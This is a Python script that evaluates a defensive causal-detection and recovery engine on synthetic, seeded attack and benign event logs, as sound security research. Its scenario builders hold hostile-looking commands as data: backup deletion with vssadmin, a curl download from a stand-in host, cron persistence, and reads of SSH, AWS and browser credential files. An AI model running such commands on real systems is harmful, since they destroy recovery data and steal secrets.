"""Evaluate the causal engine against event-by-event rules and file-integrity monitoring on constructed scenarios.

READ THIS FIRST: the scenarios are constructed by this script (seeded, reproducible), not collected from real
machines, and the same people wrote the rules and the scenarios. The numbers show how the three approaches behave
on these patterns, including the cases where the causal engine is expected to fail (slow ransomware, sync tools,
a user editing a start-up file). They are not real-world detection rates and must not be quoted as such.

Also measured with real files in temporary folders: recovery success and time, tamper resistance of the recovery
store and threat memory, CPU time and memory, and that nothing opens a network connection.

Run: python scripts/evaluate_causal_engine.py [--seed 7] [--per-family 40] [--json out.json]
"""
from __future__ import annotations

import argparse
import json
import os
import random
import shutil
import socket
import sys
import tempfile
import time
import tracemalloc
from datetime import datetime, timedelta, timezone
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from file_guard.recovery import KeyRing, RecoveryError, SnapshotStore  # noqa: E402
from firstlight_provenance import (  # noqa: E402
    _BACKUP_DESTRUCTION, _PERSISTENCE, _SENSITIVE, _SHELLS, _TEMP_OR_DOWNLOAD, _UNTRUSTED_ORIGINS, _basename, reconstruct,
)
from firstlight_threat_memory import ThreatMemory  # noqa: E402
from satark_causal_recovery import respond  # noqa: E402

BASE = datetime(2026, 12, 21, 9, 0, tzinfo=timezone.utc)
PUBLIC = ["45.33.32.156", "104.16.1.2", "151.101.1.69", "185.199.108.153"]
DOCS = ["report", "invoice", "thesis", "budget", "photo", "notes", "contract", "plan"]


class Builder:
    """Collects events and which of them are part of the attack."""

    def __init__(self, rng: random.Random, host: str = "eval"):
        self.rng, self.host, self.events, self.attack, self.pid = rng, host, [], set(), 1000
        self.clock = 0.0

    def _id(self) -> str:
        return f"ev{len(self.events):05d}"

    def at(self, seconds: float) -> str:
        return (BASE + timedelta(seconds=seconds)).isoformat().replace("+00:00", "Z")

    def new_pid(self) -> int:
        self.pid += self.rng.randint(1, 40)
        return self.pid

    def start(self, t, pid, ppid, image, parent_image="", cmd="", attack=False):
        eid = self._id()
        self.events.append({"id": eid, "type": "process_start", "time": self.at(t), "host": self.host,
                            "process": {"pid": pid, "ppid": ppid, "image": image, "cmdline": cmd or image},
                            "parent": {"image": parent_image}})
        if attack:
            self.attack.add(eid)
        return eid

    def act(self, t, kind, pid, path="", new_path="", peer="", attack=False):
        eid = self._id()
        event = {"id": eid, "type": kind, "time": self.at(t), "host": self.host, "process": {"pid": pid}}
        if path:
            event["file"] = {"path": path, "new_path": new_path}
        if peer:
            event["net"] = {"dst_ip": peer, "dst_port": 443}
        self.events.append(event)
        if attack:
            self.attack.add(eid)
        return eid

    def noise(self, start: float, span: float, count: int):
        """Unrelated normal activity running at the same time (never part of the attack)."""
        journald = self.new_pid()
        self.start(start, journald, 1, "/usr/lib/systemd/systemd-journald", "/sbin/init")
        browser = self.new_pid()
        self.start(start, browser, 1, "/usr/bin/firefox", "/sbin/init")
        editor = self.new_pid()
        self.start(start, editor, 1, "/usr/bin/gedit", "/sbin/init")
        for _ in range(count):
            t = start + self.rng.uniform(0, span)
            pick = self.rng.random()
            if pick < 0.4:
                self.act(t, "file_write", journald, "/var/log/journal/system.journal")
            elif pick < 0.7:
                self.act(t, "net_connect", browser, peer=self.rng.choice(PUBLIC))
            else:
                self.act(t, "file_write", editor, f"/home/u/notes/todo-{self.rng.randint(1, 5)}.txt")


# --------------------------------------------------------------------------------------------------------------------
# Scenario families
# --------------------------------------------------------------------------------------------------------------------

def a_dropper(b: Builder, home: str = "/home/u"):
    origin = b.rng.choice(["/usr/bin/thunderbird", "/usr/bin/libreoffice", "/usr/bin/evince", "/usr/bin/firefox"])
    o, s, d = b.new_pid(), b.new_pid(), b.new_pid()
    payload = f"/tmp/.{b.rng.choice(['cache', 'x11', 'sys'])}/{b.rng.choice(['upd', 'helper', 'svc'])}"
    b.start(10, o, 1, origin, "/sbin/init", attack=True)
    b.start(20, s, o, "/bin/bash", origin, "bash -c 'curl -so p ...'", attack=True)
    b.act(21, "net_connect", s, peer=b.rng.choice(PUBLIC), attack=True)
    b.act(22, "file_create", s, payload, attack=True)
    b.act(23, "file_chmod", s, payload, attack=True)
    b.start(24, d, s, payload, "/bin/bash", attack=True)
    if b.rng.random() < 0.6:
        b.act(25, "file_write", d, f"{home}/.config/autostart/{_basename(payload)}.desktop", attack=True)
    b.act(26, "net_connect", d, peer=b.rng.choice(PUBLIC), attack=True)


def a_ransomware(b: Builder, docs: str = "/home/u/docs", files: int | None = None, slow: bool = False):
    loader, enc = b.new_pid(), b.new_pid()
    payload = f"/home/u/Downloads/{b.rng.choice(['invoice', 'scan', 'resume'])}_{b.rng.randint(100, 999)}"
    b.start(10, loader, 1, "/bin/bash", "/sbin/init", attack=True)
    b.act(11, "net_connect", loader, peer=b.rng.choice(PUBLIC), attack=True)
    b.act(12, "file_create", loader, payload, attack=True)
    b.start(13, enc, loader, payload, "/bin/bash", attack=True)
    count = files or b.rng.randint(22, 60)
    step = 10.0 if slow else b.rng.uniform(0.05, 1.5)
    names = []
    for i in range(count):
        name = f"{docs}/{b.rng.choice(DOCS)}-{i:03d}.docx"
        names.append(name)
        t = 14 + i * step
        b.act(t, "file_write", enc, name, attack=True)
        b.act(t + 0.01, "file_rename", enc, name, name + ".locked", attack=True)
    b.act(15 + count * step, "file_create", enc, f"{docs}/HOW_TO_DECRYPT.txt", attack=True)
    return names


def a_persistence(b: Builder):
    origin = b.rng.choice(["/usr/bin/firefox", "/usr/bin/thunderbird"])
    o, s = b.new_pid(), b.new_pid()
    b.start(10, o, 1, origin, "/sbin/init", attack=True)
    b.start(20, s, o, "/bin/sh", origin, "sh -c 'echo ... >> /etc/cron.d/x'", attack=True)
    b.act(21, "file_write", s, b.rng.choice(["/etc/cron.d/sysupdate", "/home/u/.bashrc", "/etc/systemd/system/upd.service",
                                              "/home/u/.ssh/authorized_keys"]), attack=True)


def a_credential_theft(b: Builder):
    p = b.new_pid()
    b.start(10, p, 1, b.rng.choice(["/usr/bin/python3", "/usr/bin/node", "/tmp/.t/stealer"]), "/sbin/init", attack=True)
    for path in b.rng.sample(["/home/u/.ssh/id_ed25519", "/home/u/.aws/credentials", "/home/u/.ssh/id_rsa",
                              "/home/u/.mozilla/firefox/x/logins.json", "/home/u/.mozilla/firefox/x/key4.db"], 3):
        b.act(11, "file_read", p, path, attack=True)
    b.act(12, "net_connect", p, peer=b.rng.choice(PUBLIC), attack=True)


def a_recovery_destruction(b: Builder):
    c, v = b.new_pid(), b.new_pid()
    b.start(10, c, 1, "c:\\windows\\system32\\cmd.exe", "c:\\windows\\explorer.exe", attack=True)
    b.start(11, v, c, "c:\\windows\\system32\\vssadmin.exe", "c:\\windows\\system32\\cmd.exe",
            "vssadmin.exe delete shadows /all /quiet", attack=True)


def a_living_off_the_land(b: Builder):
    sh, curl, run = b.new_pid(), b.new_pid(), b.new_pid()
    target = f"/home/u/.local/bin/{b.rng.choice(['tool', 'sync', 'agent'])}"
    b.start(10, sh, 1, "/bin/bash", "/sbin/init", attack=True)
    b.start(11, curl, sh, "/usr/bin/curl", "/bin/bash", f"curl -so {target} https://x.invalid/a", attack=True)
    b.act(12, "net_connect", curl, peer=b.rng.choice(PUBLIC), attack=True)
    b.act(13, "file_create", curl, target, attack=True)
    b.start(14, run, sh, target, "/bin/bash", attack=True)


def a_slow_ransomware(b: Builder):
    a_ransomware(b, files=b.rng.randint(25, 40), slow=True)


def n_compile(b: Builder):
    sh, cc, run = b.new_pid(), b.new_pid(), b.new_pid()
    b.start(10, sh, 1, "/bin/bash", "/sbin/init")
    b.start(11, cc, sh, "/usr/bin/cc", "/bin/bash", "cc main.c")
    b.act(12, "file_create", cc, "/home/u/proj/a.out")
    b.start(13, run, sh, "/home/u/proj/a.out", "/bin/bash")


def n_package_upgrade(b: Builder):
    apt, dpkg = b.new_pid(), b.new_pid()
    b.start(10, apt, 1, "/usr/bin/apt-get", "/sbin/init")
    b.act(11, "net_connect", apt, peer=b.rng.choice(PUBLIC))
    b.start(12, dpkg, apt, "/usr/bin/dpkg", "/usr/bin/apt-get")
    for i in range(b.rng.randint(30, 80)):
        b.act(13 + i * 0.1, "file_write", dpkg, f"/usr/lib/pkg/file{i}.so")
    b.act(20, "file_write", dpkg, "/etc/systemd/system/nginx.service")


def n_backup_sync(b: Builder):
    r = b.new_pid()
    b.start(10, r, 1, b.rng.choice(["/usr/bin/rsync", "/usr/bin/rclone", "/usr/bin/syncthing"]), "/sbin/init")
    for i in range(b.rng.randint(40, 120)):
        b.act(11 + i * 0.2, "file_write", r, f"/mnt/backup/docs/f{i}.docx")


def n_editor_autosave(b: Builder):
    e = b.new_pid()
    b.start(10, e, 1, "/usr/bin/libreoffice", "/sbin/init")
    for i in range(30):
        b.act(10 + i * 300, "file_write", e, f"/home/u/docs/thesis-{i % 3}.odt")


def n_user_edits_bashrc(b: Builder):
    sh, vim = b.new_pid(), b.new_pid()
    b.start(10, sh, 1, "/bin/bash", "/sbin/init")
    b.start(11, vim, sh, "/usr/bin/vim", "/bin/bash", "vim ~/.bashrc")
    b.act(40, "file_write", vim, "/home/u/.bashrc")


def n_download_pdf(b: Builder):
    f, v = b.new_pid(), b.new_pid()
    b.start(10, f, 1, "/usr/bin/firefox", "/sbin/init")
    b.act(11, "net_connect", f, peer=b.rng.choice(PUBLIC))
    b.act(12, "file_create", f, "/home/u/Downloads/paper.pdf")
    b.start(13, v, f, "/usr/bin/evince", "/usr/bin/firefox", "evince /home/u/Downloads/paper.pdf")
    b.act(14, "file_read", v, "/home/u/Downloads/paper.pdf")


def n_git_clone(b: Builder):
    g = b.new_pid()
    b.start(10, g, 1, "/usr/bin/git", "/sbin/init", "git clone https://example.invalid/repo")
    b.act(11, "net_connect", g, peer=b.rng.choice(PUBLIC))
    for i in range(b.rng.randint(25, 90)):
        b.act(12 + i * 0.05, "file_create", g, f"/home/u/src/repo/file{i}.py")


def n_ssh_session(b: Builder):
    s = b.new_pid()
    b.start(10, s, 1, "/usr/bin/ssh", "/sbin/init", "ssh deploy@server")
    b.act(11, "file_read", s, "/home/u/.ssh/id_ed25519")
    b.act(11, "file_read", s, "/home/u/.ssh/known_hosts")
    b.act(12, "net_connect", s, peer=b.rng.choice(PUBLIC))


ATTACKS = {"dropper": a_dropper, "ransomware": a_ransomware, "persistence_from_browser": a_persistence,
           "credential_theft": a_credential_theft, "recovery_destruction": a_recovery_destruction,
           "living_off_the_land": a_living_off_the_land, "slow_ransomware": a_slow_ransomware}
BENIGN = {"compile_and_run": n_compile, "package_upgrade": n_package_upgrade, "backup_sync": n_backup_sync,
          "editor_autosave": n_editor_autosave, "user_edits_bashrc": n_user_edits_bashrc, "download_pdf": n_download_pdf,
          "git_clone": n_git_clone, "ssh_session": n_ssh_session}


# --------------------------------------------------------------------------------------------------------------------
# Detectors
# --------------------------------------------------------------------------------------------------------------------

def event_by_event(events):
    """Typical single-event rules, each judging one event with no history."""
    hits = set()
    for e in events:
        proc, file = e.get("process", {}), e.get("file", {})
        image, path = (proc.get("image") or "").replace("\\", "/").lower(), (file.get("path") or "")
        parent = _basename((e.get("parent") or {}).get("image", ""))
        if e["type"] == "process_start" and (_TEMP_OR_DOWNLOAD.search(image) or _BACKUP_DESTRUCTION.search(proc.get("cmdline", ""))
                                             or (parent in _UNTRUSTED_ORIGINS and _basename(image) in _SHELLS)):
            hits.add(e["id"])
        elif e["type"] in {"file_write", "file_create"} and _PERSISTENCE.search(path):
            hits.add(e["id"])
        elif e["type"] == "file_rename" and os.path.splitext(file.get("new_path", ""))[1] not in {"", ".tmp", ".bak"} \
                and os.path.splitext(file.get("new_path", ""))[1] != os.path.splitext(path)[1]:
            hits.add(e["id"])
        elif e["type"] == "file_read" and _SENSITIVE.search(path):
            hits.add(e["id"])
    return hits


WATCHED = ("/home/u/docs/", "/etc/", "/home/u/.config/", "/home/u/.bashrc", "/home/u/.ssh/", "/usr/lib/", "/mnt/backup/",
           "/home/u/src/", "/home/u/proj/", "/home/u/.local/", "/tmp/")


def file_integrity(events):
    """File-integrity monitoring: any change to a watched path, with no idea which process made it."""
    return {e["id"] for e in events if e["type"] in {"file_write", "file_create", "file_rename", "file_delete", "file_chmod"}
            and (e.get("file") or {}).get("path", "").startswith(WATCHED)}


def causal(events, level):
    result = reconstruct(events)
    keep = {"high": {"high"}, "medium": {"high", "medium"}, "any": {"high", "medium", "low"}}[level]
    chains = [c for c in result["chains"] if c["confidence"] in keep]
    ids = {row["event_id"] for c in chains for row in c["timeline"]}
    affected = {p for c in chains for p in c["affected"]["files_changed"] + c["affected"]["files_deleted"]}
    return bool(chains), ids, affected


def rates(tp, fp, fn, tn):
    return {"precision": round(tp / (tp + fp), 3) if tp + fp else None, "recall": round(tp / (tp + fn), 3) if tp + fn else None,
            "false_positive_rate": round(fp / (fp + tn), 3) if fp + tn else None, "tp": tp, "fp": fp, "fn": fn, "tn": tn}


def detection_eval(seed: int, per_family: int):
    rng = random.Random(seed)
    scenarios = []
    for family, make in list(ATTACKS.items()) + list(BENIGN.items()):
        for _ in range(per_family):
            b = Builder(random.Random(rng.random()))
            b.noise(0, 600, b.rng.randint(5, 40))
            make(b)
            scenarios.append((family, family in ATTACKS, b))
    detectors = {"causal_engine_high": lambda ev: causal(ev, "high"), "causal_engine_medium_or_high": lambda ev: causal(ev, "medium"),
                 "causal_engine_any_chain": lambda ev: causal(ev, "any"),
                 "event_by_event": lambda ev: (bool(event_by_event(ev)), event_by_event(ev), None),
                 "file_integrity_monitoring": lambda ev: (bool(file_integrity(ev)), file_integrity(ev), None)}
    report = {}
    for name, detect in detectors.items():
        counts = {"tp": 0, "fp": 0, "fn": 0, "tn": 0}
        per_family, completeness, corr_precision = {}, [], []
        for family, is_attack, b in scenarios:
            flagged, ids, _ = detect(b.events)
            key = ("tp" if flagged else "fn") if is_attack else ("fp" if flagged else "tn")
            counts[key] += 1
            per_family.setdefault(family, [0, 0])
            per_family[family][0] += int(flagged)
            per_family[family][1] += 1
            if is_attack and flagged:
                completeness.append(len(ids & b.attack) / len(b.attack))
                corr_precision.append(len(ids & b.attack) / len(ids) if ids else 0.0)
        report[name] = {**rates(**counts),
                        "flagged_by_family": {f: f"{n}/{t}" for f, (n, t) in per_family.items()},
                        "attack_events_linked_mean": round(sum(completeness) / len(completeness), 3) if completeness else None,
                        "linked_events_that_are_attack_mean": round(sum(corr_precision) / len(corr_precision), 3) if corr_precision else None}
    return report, len(scenarios)


# --------------------------------------------------------------------------------------------------------------------
# Recovery, tamper resistance, overhead, offline
# --------------------------------------------------------------------------------------------------------------------

def recovery_eval(seed: int, runs: int):
    rng = random.Random(seed + 1)
    results = []
    for run in range(runs):
        base = Path(tempfile.mkdtemp(prefix="satark-eval-"))
        try:
            docs = base / "docs"
            docs.mkdir()
            total = rng.randint(30, 70)
            for i in range(total):
                (docs / f"{rng.choice(DOCS)}-{i:03d}.docx").write_bytes(os.urandom(rng.randint(200, 4000)))
            store = SnapshotStore(base / "store", KeyRing(base / "keys.json"))
            before = {p.name: p.read_bytes() for p in docs.iterdir()}
            store.snapshot(docs)
            time.sleep(0.02)
            b = Builder(random.Random(rng.random()))
            names = sorted(before)
            attacked = rng.sample(names, rng.randint(22, len(names) - 3))
            untouched = [n for n in names if n not in attacked]
            honest_edit = untouched[0]
            loader, enc, editor = b.new_pid(), b.new_pid(), b.new_pid()
            now = (datetime.now(timezone.utc) - BASE).total_seconds()
            root = str(docs.resolve())
            payload = str((base / "Downloads" / "scan_1.bin").resolve())
            b.start(now, loader, 1, "/bin/bash", "/sbin/init", attack=True)
            b.act(now + 0.1, "file_create", loader, payload, attack=True)
            b.start(now + 0.2, enc, loader, payload, "/bin/bash", attack=True)
            b.start(now, editor, 1, "/usr/bin/gedit", "/sbin/init")
            for i, name in enumerate(attacked):
                path = docs / name
                path.write_bytes(bytes(x ^ 0x77 for x in path.read_bytes()))
                os.replace(path, str(path) + ".locked")
                b.act(now + 0.3 + i * 0.01, "file_write", enc, f"{root}/{name}", attack=True)
                b.act(now + 0.305 + i * 0.01, "file_rename", enc, f"{root}/{name}", f"{root}/{name}.locked", attack=True)
            (docs / honest_edit).write_bytes(b"the owner's own later edit")
            b.act(now + 1, "file_write", editor, f"{root}/{honest_edit}")
            began = time.perf_counter()
            outcome = respond(b.events, store, docs, approve=lambda plan: True)
            seconds = time.perf_counter() - began
            restored = all((docs / n).read_bytes() == before[n] for n in attacked)
            leftovers = [p.name for p in docs.iterdir() if p.name.endswith(".locked")]
            results.append({"attacked": len(attacked), "restored_all": restored, "locked_left": len(leftovers),
                            "honest_edit_kept": (docs / honest_edit).read_bytes() == b"the owner's own later edit",
                            "verified": bool(outcome["applied"] and outcome["applied"]["verification"]["ok"]), "seconds": seconds})
        finally:
            shutil.rmtree(base, ignore_errors=True)
    ok = [r for r in results if r["restored_all"] and r["verified"] and not r["locked_left"] and r["honest_edit_kept"]]
    times = sorted(r["seconds"] for r in results)
    return {"runs": runs, "fully_successful": len(ok), "files_attacked_total": sum(r["attacked"] for r in results),
            "honest_edits_preserved": sum(r["honest_edit_kept"] for r in results),
            "seconds_median": round(times[len(times) // 2], 3), "seconds_max": round(times[-1], 3)}


def tamper_eval():
    """Each attack on the stored evidence must be detected or refused."""
    checks = {}
    base = Path(tempfile.mkdtemp(prefix="satark-tamper-"))
    try:
        def fresh(name):
            root = base / name / "docs"
            root.mkdir(parents=True)
            for i in range(5):
                (root / f"f{i}.txt").write_text(f"content {i}")
            store = SnapshotStore(base / name / "store", KeyRing(base / name / "keys.json"))
            store.snapshot(root)
            return root, store

        root, store = fresh("manifest")
        path = store.dir / "manifests" / "00000001.json"
        data = json.loads(path.read_text())
        data["files"]["f0.txt"]["sha256"] = "0" * 64
        path.write_text(json.dumps(data))
        checks["altered_manifest"] = not store.recovery_points()["points"]

        root, store = fresh("replay")
        store.snapshot(root)
        shutil.copy(store.dir / "manifests" / "00000001.json", store.dir / "manifests" / "00000003.json")
        checks["replayed_manifest"] = any("file name" in p for p in store.recovery_points()["problems"])

        root, store = fresh("rollback")
        (root / "f0.txt").write_text("patched")
        store.snapshot(root)
        (store.dir / "manifests" / "00000002.json").unlink()
        checks["deleted_newest_snapshot"] = store.recovery_points()["rollback_suspected"]

        root, store = fresh("blob")
        blob = next((store.dir / "blobs").glob("*/*.bin"))
        raw = bytearray(blob.read_bytes())
        raw[-1] ^= 1
        blob.write_bytes(bytes(raw))
        try:
            store.read_blob(blob.stem)
            checks["corrupted_stored_copy"] = False
        except RecoveryError:
            checks["corrupted_stored_copy"] = True

        root, store = fresh("state")
        state = json.loads((store.dir / "state.json").read_text())
        state["seq"] = 0
        (store.dir / "state.json").write_text(json.dumps(state))
        try:
            store.recovery_points()
            checks["altered_state"] = False
        except RecoveryError:
            checks["altered_state"] = True

        root, store = fresh("journal")
        store.snapshot(root)
        lines = store.journal.path.read_bytes().splitlines()
        store.journal.path.write_bytes(lines[1] + b"\n")
        checks["journal_line_removed"] = not store.journal.verify()["ok"]

        root, store = fresh("plan")
        (root / "f1.txt").write_text("bad")
        plan = store.plan(root)
        token = store.approve(plan)
        plan["actions"][0]["sha256"] = "1" * 64
        try:
            store.apply(plan, token)
            checks["plan_changed_after_approval"] = False
        except RecoveryError:
            checks["plan_changed_after_approval"] = True

        root, store = fresh("unapproved")
        (root / "f1.txt").write_text("bad")
        try:
            store.apply(store.plan(root), "0" * 64)
            checks["restore_without_approval"] = False
        except RecoveryError:
            checks["restore_without_approval"] = True

        memory = ThreatMemory(base / "memory.sqlite3")
        rule_id = memory.propose_rule({"kind": "block_peer", "peer": "198.51.100.1"})
        memory.close()
        import sqlite3
        raw_db = sqlite3.connect(base / "memory.sqlite3")
        raw_db.execute("UPDATE rules SET status='approved', decided_by='x' WHERE id=?", (rule_id,))
        raw_db.commit()
        raw_db.close()
        memory = ThreatMemory(base / "memory.sqlite3")
        checks["rule_approved_by_editing_database"] = not memory.verify_ledger()["ok"]
        memory.close()
    finally:
        shutil.rmtree(base, ignore_errors=True)
    return {"detected_or_refused": sum(checks.values()), "attempts": len(checks), "checks": checks}


def overhead_eval():
    rows = []
    for size in (10_000, 50_000, 100_000):
        b = Builder(random.Random(size))
        b.noise(0, 3600, size - 200)
        a_ransomware(b, files=60)
        tracemalloc.start()
        cpu, wall = time.process_time(), time.perf_counter()
        reconstruct(b.events)
        cpu, wall = time.process_time() - cpu, time.perf_counter() - wall
        _, peak = tracemalloc.get_traced_memory()
        tracemalloc.stop()
        rows.append({"events": len(b.events), "cpu_seconds": round(cpu, 2), "wall_seconds": round(wall, 2),
                     "peak_memory_mb": round(peak / 1e6, 1), "events_per_second": int(len(b.events) / max(wall, 1e-9))})
    return rows


class _NoNetwork(socket.socket):
    def connect(self, *args, **kwargs):
        raise OSError("network use during the offline evaluation")


def main(argv=None):
    parser = argparse.ArgumentParser(description="Evaluate the SATARK causal engine on constructed scenarios.")
    parser.add_argument("--seed", type=int, default=7)
    parser.add_argument("--per-family", type=int, default=40)
    parser.add_argument("--recovery-runs", type=int, default=20)
    parser.add_argument("--skip-overhead", action="store_true")
    parser.add_argument("--json", type=Path)
    args = parser.parse_args(argv)
    original = socket.socket
    socket.socket = _NoNetwork  # any connection attempt fails loudly: the whole evaluation must run offline
    try:
        detection, count = detection_eval(args.seed, args.per_family)
        report = {
            "label": "CONSTRUCTED SCENARIOS, not real-world data; rules and scenarios share authors; not detection rates.",
            "seed": args.seed, "scenarios": count, "detection": detection,
            "recovery": recovery_eval(args.seed, args.recovery_runs), "tamper_resistance": tamper_eval(),
            "overhead": [] if args.skip_overhead else overhead_eval(), "offline": "no network connection was opened",
        }
    finally:
        socket.socket = original
    text = json.dumps(report, indent=2)
    if args.json:
        args.json.write_text(text, encoding="utf-8")
    print(text)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
